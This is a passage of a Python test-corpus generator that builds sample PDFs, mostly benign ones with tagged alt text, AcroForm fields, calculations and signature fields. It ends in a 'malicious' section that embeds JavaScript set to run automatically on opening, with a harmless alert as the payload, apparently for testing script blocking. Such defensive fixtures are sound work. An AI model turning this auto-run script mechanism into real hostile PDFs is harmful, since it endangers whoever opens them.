    kept = field(0, "page_one", TAGGED_PAGE_ONE_VALUE)
    gone = field(1, "page_two", TAGGED_PAGE_TWO_VALUE)
    for index, tag, text, widget in [(0, "P", "Tagged page one", kept), (1, "Figure", "Tagged page two", gone)]:
        doc.set_page(index, Page(
            extra_content=f"/{tag} <</MCID 0>> BDC\nBT /F1 14 Tf 72 720 Td {pdf_string(text)} Tj ET\nEMC\n"
            .encode("latin-1"),
            annots=[widget],
            extra=f" /StructParents {index}",
        ))
    doc.catalog_extra = (
        f" /StructTreeRoot {tree_root} 0 R /MarkInfo << /Marked true >>"
        f" /AcroForm << /Fields [{kept} 0 R {gone} 0 R] /DA (/Helv 0 Tf 0 g) >>"
    )
    return doc.build()


ALT_TEXT_SECRET = "ALTSECRET42"


def benign_alt_text_shared_form() -> bytes:
    """Two tagged pages drawing the same Form XObject with inline /ActualText (ADR 0038, #803)."""
    doc = Document("alt-text-shared-form")
    doc.reserve_pages(2)
    tree_root = doc.pdf.reserve()
    document_elem = doc.pdf.reserve()
    p1_elem = doc.pdf.add(
        f"<< /Type /StructElem /S /P /P {document_elem} 0 R /Pg {doc.page_nums[0]} 0 R /K 0 >>"
    )
    p2_elem = doc.pdf.add(
        f"<< /Type /StructElem /S /P /P {document_elem} 0 R /Pg {doc.page_nums[1]} 0 R /K 0 >>"
    )
    form_elem = doc.pdf.add(
        f"<< /Type /StructElem /S /Span /P {document_elem} 0 R /K 0 >>"
    )
    doc.pdf.set(
        document_elem,
        f"<< /Type /StructElem /S /Document /P {tree_root} 0 R"
        f" /K [{p1_elem} 0 R {p2_elem} 0 R {form_elem} 0 R] >>",
    )
    parent_tree = doc.pdf.add(
        f"<< /Nums [0 [{p1_elem} 0 R] 1 [{p2_elem} 0 R] 2 [{form_elem} 0 R]] >>"
    )
    doc.pdf.set(
        tree_root,
        f"<< /Type /StructTreeRoot /K {document_elem} 0 R /ParentTree {parent_tree} 0 R"
        " /ParentTreeNextKey 3 >>",
    )

    shared_form = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Form /BBox [0 0 612 792] /StructParents 2 /Resources << >>",
        (
            f"/Span <</MCID 0 /ActualText {pdf_string(ALT_TEXT_SECRET)}>> BDC\n"
            "0.2 0.4 0.8 rg 400 640 40 20 re f\n"
            "EMC\n"
        ).encode("latin-1"),
    )

    doc.set_page(0, Page(
        extra_content=(
            "/P <</MCID 0>> BDC\n"
            "BT /F1 18 Tf 72 700 Td (Shared form page one) Tj ET\n"
            f"BT /F1 18 Tf 72 650 Td {pdf_string(ALT_TEXT_SECRET)} Tj ET\n"
            "EMC\n"
            "q /Fm1 Do Q\n"
        ).encode("latin-1"),
        resources=f"/XObject << /Fm1 {shared_form} 0 R >> ",
        extra=" /StructParents 0",
    ))
    doc.set_page(1, Page(
        extra_content=(
            "/P <</MCID 0>> BDC\n"
            "BT /F1 18 Tf 72 700 Td (Shared form page two) Tj ET\n"
            "EMC\n"
            "q /Fm1 Do Q\n"
        ).encode("latin-1"),
        resources=f"/XObject << /Fm1 {shared_form} 0 R >> ",
        extra=" /StructParents 1",
    ))
    doc.catalog_extra = f" /StructTreeRoot {tree_root} 0 R /MarkInfo << /Marked true >>"
    return doc.build()


def benign_alt_text_nested_forms() -> bytes:
    """One tagged page drawing Form A (named /Properties /ActualText) -> Form B (inline /Alt) (ADR 0038, #803)."""
    doc = Document("alt-text-nested-forms")
    doc.reserve_pages(1)
    tree_root = doc.pdf.reserve()
    document_elem = doc.pdf.reserve()
    p_elem = doc.pdf.add(
        f"<< /Type /StructElem /S /P /P {document_elem} 0 R /Pg {doc.page_nums[0]} 0 R /K 0 >>"
    )
    form_a_elem = doc.pdf.add(
        f"<< /Type /StructElem /S /Span /P {document_elem} 0 R /K 0 >>"
    )
    form_b_elem = doc.pdf.add(
        f"<< /Type /StructElem /S /Span /P {document_elem} 0 R /K 0 >>"
    )
    doc.pdf.set(
        document_elem,
        f"<< /Type /StructElem /S /Document /P {tree_root} 0 R"
        f" /K [{p_elem} 0 R {form_a_elem} 0 R {form_b_elem} 0 R] >>",
    )
    parent_tree = doc.pdf.add(
        f"<< /Nums [0 [{p_elem} 0 R] 1 [{form_a_elem} 0 R] 2 [{form_b_elem} 0 R]] >>"
    )
    doc.pdf.set(
        tree_root,
        f"<< /Type /StructTreeRoot /K {document_elem} 0 R /ParentTree {parent_tree} 0 R"
        " /ParentTreeNextKey 3 >>",
    )

    form_b = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Form /BBox [0 0 612 792] /StructParents 2 /Resources << >>",
        (
            f"/Span <</MCID 0 /Alt {pdf_string(ALT_TEXT_SECRET)}>> BDC\n"
            "0.8 0.3 0.2 rg 440 640 30 20 re f\n"
            "EMC\n"
        ).encode("latin-1"),
    )
    prop_a = doc.pdf.add(f"<< /MCID 0 /ActualText {pdf_string(ALT_TEXT_SECRET)} >>")
    form_a = doc.pdf.add_stream(
        f"/Type /XObject /Subtype /Form /BBox [0 0 612 792] /StructParents 1"
        f" /Resources << /Properties << /FPA {prop_a} 0 R >> /XObject << /FmB {form_b} 0 R >> >>",
        (
            "/Span /FPA BDC\n"
            "0.2 0.6 0.3 rg 400 640 30 20 re f\n"
            "EMC\n"
            "q /FmB Do Q\n"
        ).encode("latin-1"),
    )

    doc.set_page(0, Page(
        extra_content=(
            "/P <</MCID 0>> BDC\n"
            "BT /F1 18 Tf 72 700 Td (Nested forms page one) Tj ET\n"
            f"BT /F1 18 Tf 72 650 Td {pdf_string(ALT_TEXT_SECRET)} Tj ET\n"
            "EMC\n"
            "q /FmA Do Q\n"
        ).encode("latin-1"),
        resources=f"/XObject << /FmA {form_a} 0 R >> ",
        extra=" /StructParents 0",
    ))
    doc.catalog_extra = f" /StructTreeRoot {tree_root} 0 R /MarkInfo << /Marked true >>"
    return doc.build()


def benign_alt_text_mixed() -> bytes:
    """One tagged page combining inline BDC /ActualText, named /Properties /Alt, and StructElem /Alt (ADR 0038, #803)."""
    doc = Document("alt-text-mixed")
    doc.reserve_pages(1)
    tree_root = doc.pdf.reserve()
    document_elem = doc.pdf.reserve()
    span_inline = doc.pdf.add(
        f"<< /Type /StructElem /S /Span /P {document_elem} 0 R /Pg {doc.page_nums[0]} 0 R /K 0 >>"
    )
    fig_named = doc.pdf.add(
        f"<< /Type /StructElem /S /Figure /P {document_elem} 0 R /Pg {doc.page_nums[0]} 0 R /K 1 >>"
    )
    fig_struct = doc.pdf.add(
        f"<< /Type /StructElem /S /Figure /P {document_elem} 0 R /Pg {doc.page_nums[0]} 0 R /K 2"
        f" /Alt {pdf_string(ALT_TEXT_SECRET)} >>"
    )
    doc.pdf.set(
        document_elem,
        f"<< /Type /StructElem /S /Document /P {tree_root} 0 R"
        f" /K [{span_inline} 0 R {fig_named} 0 R {fig_struct} 0 R] >>",
    )
    parent_tree = doc.pdf.add(
        f"<< /Nums [0 [{span_inline} 0 R {fig_named} 0 R {fig_struct} 0 R]] >>"
    )
    doc.pdf.set(
        tree_root,
        f"<< /Type /StructTreeRoot /K {document_elem} 0 R /ParentTree {parent_tree} 0 R"
        " /ParentTreeNextKey 1 >>",
    )

    prop_mc1 = doc.pdf.add(f"<< /MCID 1 /Alt {pdf_string(ALT_TEXT_SECRET)} >>")
    doc.set_page(0, Page(
        extra_content=(
            "BT /F1 18 Tf 72 700 Td (Mixed alt text page one) Tj ET\n"
            f"/Span <</MCID 0 /ActualText {pdf_string(ALT_TEXT_SECRET)}>> BDC\n"
            f"BT /F1 18 Tf 72 650 Td {pdf_string(ALT_TEXT_SECRET)} Tj ET\n"
            "EMC\n"
            "/Figure /MC1 BDC\n"
            "0.2 0.6 0.3 rg 400 640 30 20 re f\n"
            "EMC\n"
            "/Figure <</MCID 2>> BDC\n"
            "0.2 0.4 0.8 rg 440 640 30 20 re f\n"
            "EMC\n"
        ).encode("latin-1"),
        resources=f"/Properties << /MC1 {prop_mc1} 0 R >> ",
        extra=" /StructParents 0",
    ))
    doc.catalog_extra = f" /StructTreeRoot {tree_root} 0 R /MarkInfo << /Marked true >>"
    return doc.build()


FORM_NAME_VALUE = "Jane Q. Public"
FORM_LOCKED_VALUE = "Locked value"


def benign_form_fields() -> bytes:
    """One page of an AcroForm with every kind of field the app fills (B2-09), and no script."""
    doc = Document("form-fields")
    doc.reserve_pages(1)
    page = doc.page_nums[0]
    helv = doc.pdf.add("<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>")

    def widget(rect: str, body: str) -> int:
        return doc.pdf.add(
            f"<< /Type /Annot /Subtype /Widget /Rect [{rect}] /F 4 /P {page} 0 R"
            f" /MK << /BC [0] /BG [1] >> {body} >>"
        )

    def states(on: str) -> str:
        """The appearance streams of a check box or radio button: drawn when on, empty when off."""
        mark = doc.pdf.add_stream(
            "/Type /XObject /Subtype /Form /BBox [0 0 18 18]", b"q 0 g 4 4 10 10 re f Q"
        )
        blank = doc.pdf.add_stream("/Type /XObject /Subtype /Form /BBox [0 0 18 18]", b"")
        return f"/AP << /N << /{on} {mark} 0 R /Off {blank} 0 R >> >> /AS /Off"

    name = widget("72 650 300 674", f"/FT /Tx /T (name) /TU (Your name) /V {pdf_string(FORM_NAME_VALUE)}")
    notes = widget("72 560 300 640", "/FT /Tx /Ff 4096 /T (notes) /TU (Notes)")
    code = widget("72 520 140 544", "/FT /Tx /T (code) /TU (Code of at most five characters) /MaxLen 5")
    agree = widget("72 480 90 498", f"/FT /Btn /T (agree) /TU (I agree) /V /Off {states('Yes')}")
    choices = [(label, widget(rect, f"/Parent 0 0 R {states(label)}")) for label, rect in
               [("Small", "72 440 90 458"), ("Medium", "132 440 150 458"), ("Large", "192 440 210 458")]]
    size = doc.pdf.add(
        "<< /FT /Btn /Ff 32768 /T (size) /TU (Size) /V /Off /Kids ["
        + " ".join(f"{number} 0 R" for _, number in choices) + "] >>"
    )
    for _, number in choices:
        doc.pdf.set(number, doc.pdf.objects[number - 1].decode("latin-1").replace("/Parent 0 0 R", f"/Parent {size} 0 R"))
    country = widget(
        "72 390 300 414",
        "/FT /Ch /Ff 131072 /T (country) /TU (Country) /V (TW)"
        " /Opt [[(TW) (Taiwan)] [(JP) (Japan)] [(US) (United States)]]",
    )
    fruit = widget(
        "72 300 200 370",
        "/FT /Ch /T (fruit) /TU (Fruit) /V (banana) /Opt [(apple) (banana) (cherry)]",
    )
    locked = widget("72 250 300 274", f"/FT /Tx /Ff 1 /T (locked) /V {pdf_string(FORM_LOCKED_VALUE)}")
    must = widget("72 210 300 234", "/FT /Tx /Ff 2 /T (must) /TU (Required)")
    top_level = [name, notes, code, agree, size, country, fruit, locked, must]
    annots = [name, notes, code, agree, *[number for _, number in choices], country, fruit, locked, must]
    labels = [
        (20, 658, "Name"), (20, 620, "Notes"), (20, 524, "Code"), (20, 484, "Agree"),
        (20, 444, "Size"), (20, 394, "Country"), (20, 340, "Fruit"), (20, 254, "Locked"), (20, 214, "Required"),
    ]
    doc.set_page(0, Page(lines=[(72, 740, 16, "Form with every kind of field")] + [(x, y, 10, t) for x, y, t in labels],
                         annots=annots))
    doc.catalog_extra = (
        f" /AcroForm << /Fields [{' '.join(f'{n} 0 R' for n in top_level)}] /NeedAppearances true"
        f" /DA (/Helv 11 Tf 0 g) /DR << /Font << /Helv {helv} 0 R >> >> >>"
    )
    return doc.build()


def calculation_form(name: str, title: str, fields: list[tuple[str, str, str]]) -> bytes:
    """One page of an AcroForm with `fields` (name, tooltip, dictionary entries) below each other; the last one is
    calculated, and is the only one in the calculation order."""
    doc = Document(name)
    doc.reserve_pages(1)
    page = doc.page_nums[0]
    helv = doc.pdf.add("<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>")
    widgets, lines = [], [(72, 740, 16, title)]
    for index, (field, label, entries) in enumerate(fields):
        bottom = 650 - 50 * index
        widgets.append(doc.pdf.add(
            f"<< /Type /Annot /Subtype /Widget /Rect [150 {bottom} 300 {bottom + 24}] /F 4 /P {page} 0 R"
            f" /MK << /BC [0] /BG [1] >> /FT /Tx /T ({field}) /TU ({label}) {entries} >>"
        ))
        lines.append((72, bottom + 8, 10, label))
    doc.set_page(0, Page(lines=lines, annots=widgets))
    doc.catalog_extra = (
        f" /AcroForm << /Fields [{' '.join(f'{number} 0 R' for number in widgets)}] /CO [{widgets[-1]} 0 R]"
        f" /DA (/Helv 11 Tf 0 g) /DR << /Font << /Helv {helv} 0 R >> >> >>"
    )
    return doc.build()


def script_action(event: str, script: str) -> str:
    return f"/{event} << /S /JavaScript /JS {pdf_string(script)} >>"


NUMBER_KEYSTROKE = script_action("K", 'AFNumber_Keystroke(2, 0, 0, 0, "", false);')
NUMBER_FORMAT = script_action("F", 'AFNumber_Format(2, 0, 0, 0, "", false);')
SUM_OF_TWO = script_action("C", 'AFSimple_Calculate("SUM", new Array("first", "second"));')


def benign_form_calculation() -> bytes:
    """The usual calculated form (#238, ADR 0021): numbers that are checked and formatted, and their sum."""
    number = f"/AA << {NUMBER_KEYSTROKE} {NUMBER_FORMAT} >>"
    return calculation_form("form-calculation", "Form with a calculated total", [
        ("first", "First number", number),
        ("second", "Second number", number),
        ("total", "Total", f"/Ff 1 /AA << {SUM_OF_TWO} {NUMBER_FORMAT} >>"),
    ])


def benign_form_calculation_total_only() -> bytes:
    """As above, but only the total has scripts: the fields the user types in have none (#238)."""
    return calculation_form("form-calculation-total-only", "Form where only the total has a script", [
        ("first", "First number", ""),
        ("second", "Second number", ""),
        ("total", "Total", f"/Ff 1 /AA << {SUM_OF_TWO} {NUMBER_FORMAT} >>"),
    ])


def benign_form_detection() -> bytes:
    """A printed form without fields, to look for them on (B9-09, #929): what a form is made of, the
    same on a turned page, a page with a field already, and a page of plain text with rules."""
    doc = Document("form-detection")
    doc.reserve_pages(4)
    cjk = add_cjk_font(doc, "姓名電話：")

    def words(x: int, y: int, text: str, size: int = 12) -> str:
        if text.isascii():
            return f"BT /F1 {size} Tf {x} {y} Td {pdf_string(text)} Tj ET\n"
        return f"BT /F2 {size} Tf {x} {y} Td <{text.encode('utf-16-be').hex().upper()}> Tj ET\n"

    def rule(x0: int, x1: int, y: int) -> str:
        return f"{x0} {y} m {x1} {y} l S\n"

    def box(x: int, y: int, width: int, height: int) -> str:
        return f"{x} {y} {width} {height} re S\n"

    form = "0.5 w\n" + words(72, 740, "Application form", 20)
    # Lines after a label, and one line below two labels.
    form += words(72, 700, "Name:") + rule(110, 300, 698) + words(320, 700, "Phone:") + rule(362, 540, 698)
    form += words(72, 670, "姓名：") + words(320, 670, "電話：") + rule(72, 540, 666)
    # A box, two check boxes, and boxes of single digits, which are not suggested.
    form += words(72, 636, "Address") + box(130, 628, 410, 22)
    form += box(72, 596, 10, 10) + words(88, 597, "Yes") + box(140, 596, 10, 10) + words(156, 597, "No")
    form += words(72, 566, "ID") + "".join(box(110 + 18 * n, 560, 18, 18) for n in range(8))
    # A table with a shaded heading; its borders are thin filled rectangles, as Word writes them.
    form += "0.9 g 72 506 468 24 re f 0 g\n" + words(78, 514, "Item") + words(206, 514, "Amount")
    form += "".join(f"72 {y} 468 0.5 re f\n" for y in (530, 506, 482, 458))
    form += "".join(f"{x} 458 0.5 72.5 re f\n" for x in (72, 200, 540))
    # A tall box below its label, a row of underscores, and a box with words in it.
    form += words(72, 430, "Comments:") + box(72, 340, 468, 80)
    form += words(72, 300, "Signature " + "_" * 30)
    form += box(72, 240, 200, 24) + words(80, 248, "Office use only")
    fonts = f"/F2 {cjk} 0 R "
    doc.set_page(0, Page(extra_content=form.encode("latin-1"), fonts=fonts))

    # As the reader sees it this page is 792 wide and 612 high, and its words are upright.
    turned = "0 1 -1 0 612 0 cm 0.5 w\n" + words(72, 540, "Page two is turned", 20)
    turned += words(72, 500, "Date:") + rule(110, 300, 498)
    turned += words(72, 460, "City") + box(110, 452, 300, 22)
    turned += box(72, 420, 10, 10) + words(88, 421, "Agree")
    doc.set_page(1, Page(extra_content=turned.encode("latin-1"), extra=" /Rotate 90"))

    helv = doc.pdf.add("<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>")
    name = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /Rect [110 669 300 685] /F 4 /P {doc.page_nums[2]} 0 R"
        " /FT /Tx /T (Email) /DA (/Helv 11 Tf 0 g) >>"
    )
    partly = "0.5 w\n" + words(72, 740, "One field is there", 20)
    # Lower than on page one: words at the same place on several pages are a header to the Word export.
    partly += words(72, 670, "Name:") + rule(110, 300, 668)
    partly += words(72, 630, "Email:") + rule(110, 300, 628)
    doc.set_page(2, Page(extra_content=partly.encode("latin-1"), annots=[name]))
    doc.catalog_extra = (
        f" /AcroForm << /Fields [{name} 0 R] /DA (/Helv 11 Tf 0 g) /DR << /Font << /Helv {helv} 0 R >> >> >>"
    )

    plain = "0.5 w\n" + box(36, 36, 540, 720) + words(72, 700, "Chapter one", 20) + rule(72, 540, 692)
    for n in range(12):
        plain += words(72, 660 - 16 * n, "Nothing on this page is to be filled in, whatever its lines look like.")
    plain += rule(72, 200, 466)  # words of the last line underlined
    plain += "".join(box(72 + 156 * n, 400, 156, 20) + words(80 + 156 * n, 406, f"Cell {n + 1}") for n in range(3))
    plain += "0.2 0.3 0.6 rg 72 360 468 20 re f 0 g\n"
    plain += rule(72, 216, 120) + words(72, 106, "1. A footnote below its rule.", 9)
    doc.set_page(3, Page(extra_content=plain.encode("latin-1")))
    return doc.build()


def malformed_form_detection_grid() -> bytes:
    """Page one is a grid with far more lines and cells than are looked at for form fields; page two
    has one line to write on (B9-09, #929)."""
    doc = Document("form-detection-grid")
    grid = "0.1 w\n" + "".join(f"0 {n * 0.25:.2f} m 612 {n * 0.25:.2f} l S\n" for n in range(3000))
    grid += "".join(f"{n * 0.25:.2f} 0 m {n * 0.25:.2f} 792 l S\n" for n in range(2400))
    doc.add_pages([
        Page(extra_content=grid.encode("latin-1")),
        Page(lines=[(72, 700, 12, "Name:")], extra_content=b"110 698 m 300 698 l S\n"),
    ])
    return doc.build()


def benign_form_data_export() -> bytes:
    """AcroForm with every field kind, CJK/special names, dotted hierarchy, and excluded fields (B9-05, #905)."""
    doc = Document("form-data-export")
    doc.reserve_pages(1)
    page = doc.page_nums[0]
    helv = doc.pdf.add("<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>")

    def widget(rect: str, body: str, *, flags: int = 4) -> int:
        return doc.pdf.add(
            f"<< /Type /Annot /Subtype /Widget /Rect [{rect}] /F {flags} /P {page} 0 R"
            f" /MK << /BC [0] /BG [1] >> {body} >>"
        )

    def states(on: str, *, checked: bool = False) -> str:
        mark = doc.pdf.add_stream(
            "/Type /XObject /Subtype /Form /BBox [0 0 18 18]", b"q 0 g 4 4 10 10 re f Q"
        )
        blank = doc.pdf.add_stream("/Type /XObject /Subtype /Form /BBox [0 0 18 18]", b"")
        active = on if checked else "Off"
        return f"/AP << /N << /{on} {mark} 0 R /Off {blank} 0 R >> >> /AS /{active}"

    # 1. Text field with CJK, XML/PDF special characters.
    name_val = utf16_hex('林小明 <"A" & \'B\'> )\\')
    name = widget(
        "72 700 300 724",
        f"/FT /Tx /T (name) /TU (Your name) /V {name_val}",
    )
    # 2. Multiline text field with newline, comma, quotes.
    notes_val = utf16_hex('第一行\n第二行, "quoted"')
    notes = widget(
        "72 640 300 690",
        f"/FT /Tx /Ff 4096 /T (notes) /TU (Notes) /V {notes_val}",
    )
    # 3. Checked check box.
    agree = widget(
        "72 605 90 623",
        f"/FT /Btn /T (agree) /TU (Agree) /V /Yes {states('Yes', checked=True)}",
    )
    # 4. Check box whose state name has spaces, #, parentheses, and slash.
    special_state = "Option#20#231#20#28A#2FB#29"
    special_box = widget(
        "120 605 138 623",
        f"/FT /Btn /T (special_box) /TU (Special) /V /{special_state} {states(special_state, checked=True)}",
    )
    # 5. Radio group of three with Medium selected.
    radio_kids = [
        (label, widget(rect, f"/Parent 0 0 R {states(label, checked=(label == 'Medium'))}"))
        for label, rect in [
            ("Small", "72 565 90 583"),
            ("Medium", "132 565 150 583"),
            ("Large", "192 565 210 583"),
        ]
    ]
    size = doc.pdf.add(
        "<< /FT /Btn /Ff 32768 /T (size) /TU (Size) /V /Medium /Kids ["
        + " ".join(f"{n} 0 R" for _, n in radio_kids) + "] >>"
    )
    for _, n in radio_kids:
        doc.pdf.set(n, doc.pdf.objects[n - 1].decode("latin-1").replace("/Parent 0 0 R", f"/Parent {size} 0 R"))

    # 6. Combo box with export value distinct from display label.
    country = widget(
        "72 525 300 549",
        "/FT /Ch /Ff 131072 /T (country) /TU (Country) /V (TW)"
        " /Opt [[(TW) (Taiwan)] [(JP) (Japan)] [(US) (United States)]]",
    )
    # 7. List box with export value distinct from display label.
    fruit = widget(
        "72 450 220 515",
        "/FT /Ch /T (fruit) /TU (Fruit) /V (code_banana)"
        " /Opt [[(code_apple) (Apple)] [(code_banana) (Banana)] [(code_cherry) (Cherry)]]",
    )

    # 8. Dotted hierarchy with CJK names and invalid XML element names.
    parent_person = doc.pdf.reserve()
    child_zh = widget(
        "72 410 300 434",
        f"/Parent {parent_person} 0 R /FT /Tx /T {utf16_hex('姓名')} /V {utf16_hex('王大明')}",
    )
    child_special = widget(
        "72 375 300 399",
        f"/Parent {parent_person} 0 R /FT /Tx /T (1st addr/zip) /V {utf16_hex('100 臺北市')}",
    )
    doc.pdf.set(
        parent_person,
        f"<< /T {utf16_hex('申請人')} /Kids [{child_zh} 0 R {child_special} 0 R] >>",
    )

    # 9. Field name starting with reserved `xml` and XML special characters.
    xml_special = widget(
        "72 335 300 359",
        f"/FT /Tx /T {pdf_string('xml<tag>&\"1')} /V (safe)",
    )

    # 10. Excluded fields: password, hidden, NoView, push button, signature field.
    password = widget(
        "72 295 300 319",
        "/FT /Tx /Ff 8192 /T (secret_pw) /TU (Password) /V (TOP_SECRET_PW_905)",
    )
    hidden = widget(
        "72 255 300 279",
        "/FT /Tx /T (hidden_track) /V (HIDDEN_SECRET_905)",
        flags=2,
    )
    noview = widget(
        "72 215 300 239",
        "/FT /Tx /T (noview_track) /V (NOVIEW_SECRET_905)",
        flags=32,
    )
    push_btn = widget(
        "72 175 160 199",
        "/FT /Btn /Ff 65536 /T (push_btn)",
    )
    sig_field = widget(
        "72 125 260 165",
        "/FT /Sig /T (sig_field)",
    )

    top_level = [
        name, notes, agree, special_box, size, country, fruit,
        parent_person, xml_special, password, hidden, noview, push_btn, sig_field,
    ]
    annots = [
        name, notes, agree, special_box, *[n for _, n in radio_kids], country, fruit,
        child_zh, child_special, xml_special, password, hidden, noview, push_btn, sig_field,
    ]
    doc.set_page(
        0,
        Page(lines=[(72, 750, 16, "Form data export sample")], annots=annots),
    )
    doc.catalog_extra = (
        f" /AcroForm << /Fields [{' '.join(f'{n} 0 R' for n in top_level)}] /NeedAppearances true"
        f" /DA (/Helv 11 Tf 0 g) /DR << /Font << /Helv {helv} 0 R >> >> >>"
    )
    return doc.build()


def benign_signed() -> bytes:
    return signed_sample("signed", SIGNED_TEXT, certify=False)


def benign_signed_docmdp() -> bytes:
    return signed_sample("signed-docmdp-p1", CERTIFIED_TEXT, certify=True)


PERMS_UR3_TEXT = "Catalog with existing /Perms /UR3 entry (no /DocMDP)"


def benign_perms_ur3() -> bytes:
    """One page whose Catalog already has `/Perms << /UR3 ... >>` without `/DocMDP` (B9-03)."""
    doc = single_page_doc("perms-ur3", [(72, 720, 20, PERMS_UR3_TEXT)])
    ur3 = doc.pdf.add(
        "<< /Type /Sig /Filter /Adobe.PPKLite /SubFilter /adbe.pkcs7.detached"
        " /Reference [<< /Type /SigRef /TransformMethod /UR3"
        " /TransformParams << /Type /TransformParams /V /2.2 /Document [/FullSave] >> >>] >>"
    )
    doc.catalog_extra = f" /Perms << /UR3 {ur3} 0 R >>"
    return doc.build()


def benign_signature_field_unsigned() -> bytes:
    """One page with one visible empty signature field (#902)."""
    doc = Document("signature-field-unsigned")
    doc.reserve_pages(1)
    field = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Sig /T (ApplicantSig)"
        f" /Rect [72 100 320 172] /F 4 /P {doc.page_nums[0]} 0 R >>"
    )
    doc.catalog_extra += f" /AcroForm << /Fields [{field} 0 R] >>"
    doc.set_page(0, Page(lines=[(72, 720, 18, "Empty signature field sample")], annots=[field]))
    return doc.build()


def benign_signature_fields_two_pages() -> bytes:
    """Two pages with one visible empty signature field on each page (#902)."""
    doc = Document("signature-fields-two-pages")
    doc.reserve_pages(2)
    f1 = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Sig /T (Page1Sig)"
        f" /Rect [72 120 300 190] /F 4 /P {doc.page_nums[0]} 0 R >>"
    )
    f2 = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Sig /T (Page2Sig)"
        f" /Rect [72 120 300 190] /F 4 /P {doc.page_nums[1]} 0 R >>"
    )
    doc.catalog_extra += f" /AcroForm << /Fields [{f1} 0 R {f2} 0 R] >>"
    doc.set_page(0, Page(lines=[(72, 720, 18, "Two-page signature form - Page 1")], annots=[f1]))
    doc.set_page(1, Page(lines=[(72, 720, 18, "Two-page signature form - Page 2")], annots=[f2]))
    return doc.build()


def benign_signature_field_hidden() -> bytes:
    """One page with a hidden empty signature field (/F 2, #902)."""
    doc = Document("signature-field-hidden")
    doc.reserve_pages(1)
    field = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Sig /T (HiddenSig)"
        f" /Rect [72 100 300 172] /F 2 /P {doc.page_nums[0]} 0 R >>"
    )
    doc.catalog_extra += f" /AcroForm << /Fields [{field} 0 R] >>"
    doc.set_page(0, Page(lines=[(72, 720, 18, "Hidden signature field sample")], annots=[field]))
    return doc.build()


def benign_signature_field_locked() -> bytes:
    """One page with an empty signature field carrying /Lock (FieldMDP, #902)."""
    doc = Document("signature-field-locked")
    doc.reserve_pages(1)
    lock = doc.pdf.add("<< /Type /SigFieldLock /Action /All >>")
    field = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Sig /T (LockedSig)"
        f" /Rect [72 100 320 172] /F 4 /Lock {lock} 0 R /P {doc.page_nums[0]} 0 R >>"
    )
    doc.catalog_extra += f" /AcroForm << /Fields [{field} 0 R] >>"
    doc.set_page(0, Page(lines=[(72, 720, 18, "Locked signature field sample")], annots=[field]))
    return doc.build()


def benign_signature_field_seed_value() -> bytes:
    """One page with an empty signature field carrying /SV (seed value, #902)."""
    doc = Document("signature-field-seed-value")
    doc.reserve_pages(1)
    sv = doc.pdf.add("<< /Type /SV /Filter /Adobe.PPKLite /Ff 1 >>")
    field = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Sig /T (SeedValueSig)"
        f" /Rect [72 100 320 172] /F 4 /SV {sv} 0 R /P {doc.page_nums[0]} 0 R >>"
    )
    doc.catalog_extra += f" /AcroForm << /Fields [{field} 0 R] >>"
    doc.set_page(0, Page(lines=[(72, 720, 18, "Seed value signature field sample")], annots=[field]))
    return doc.build()


def benign_signature_fields_one_signed_one_unsigned() -> bytes:
    """One page with one already-signed field and one empty signature field (#902)."""
    doc = Document("signature-fields-one-signed-one-unsigned")
    doc.reserve_pages(1)
    signed_field = doc.pdf.reserve()
    signature = doc.pdf.reserve()
    empty_field = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Widget /FT /Sig /T (Countersignature)"
        f" /Rect [320 100 540 172] /F 4 /P {doc.page_nums[0]} 0 R >>"
    )
    doc.pdf.set(
        signature,
        "<< /Type /Sig /Filter /Adobe.PPKLite /SubFilter /adbe.pkcs7.detached"
        f" /Name {pdf_string(SIGNER_NAME)} /Reason (Test corpus sample; the certificate is not trusted)"
        " /M (D:20260101000000Z)"
        f" /ByteRange {BYTE_RANGE_PLACEHOLDER} /Contents <{'0' * SIGNATURE_HEX_DIGITS}> >>",
    )
    doc.pdf.set(
        signed_field,
        f"<< /Type /Annot /Subtype /Widget /FT /Sig /T (Signature1) /V {signature} 0 R"
        f" /Rect [72 100 280 172] /F 132 /P {doc.page_nums[0]} 0 R >>",
    )
    doc.catalog_extra += f" /AcroForm << /Fields [{signed_field} 0 R {empty_field} 0 R] /SigFlags 3 >>"
    doc.set_page(
        0,
        Page(
            lines=[(72, 720, 18, "One signed and one empty signature field")],
            annots=[signed_field, empty_field],
        ),
    )
    data = bytearray(doc.build())

    start = data.index(b"<" + b"0" * SIGNATURE_HEX_DIGITS + b">")
    end = start + SIGNATURE_HEX_DIGITS + 2
    byte_range = f"[0 {start} {end} {len(data) - end}]".ljust(len(BYTE_RANGE_PLACEHOLDER)).encode("ascii")
    at = data.index(BYTE_RANGE_PLACEHOLDER.encode("ascii"))
    data[at:at + len(byte_range)] = byte_range
    cms = cms_detached_signature(bytes(data[:start] + data[end:])).hex().upper()
    if len(cms) > SIGNATURE_HEX_DIGITS:
        raise AssertionError("the CMS signature does not fit in /Contents")
    data[start + 1:end - 1] = cms.ljust(SIGNATURE_HEX_DIGITS, "0").encode("ascii")
    return bytes(data)


# --------------------------------------------------------------------------- malicious


JS = pdf_string("app.alert('This script must never run.');")


def malicious_js_document() -> bytes:
    doc = single_page_doc("js-document-level", [(72, 720, 14, "Document-level JavaScript (name tree)")])
    action = doc.pdf.add(f"<< /S /JavaScript /JS {JS} >>")
    doc.catalog_extra = f" /Names << /JavaScript << /Names [(init) {action} 0 R] >> >>"
    return doc.build()


def malicious_openaction_js() -> bytes:
    doc = single_page_doc("openaction-js", [(72, 720, 14, "/OpenAction JavaScript")])
    doc.catalog_extra = f" /OpenAction << /S /JavaScript /JS {JS} >>"
    return doc.build()


def malicious_openaction_uri() -> bytes:
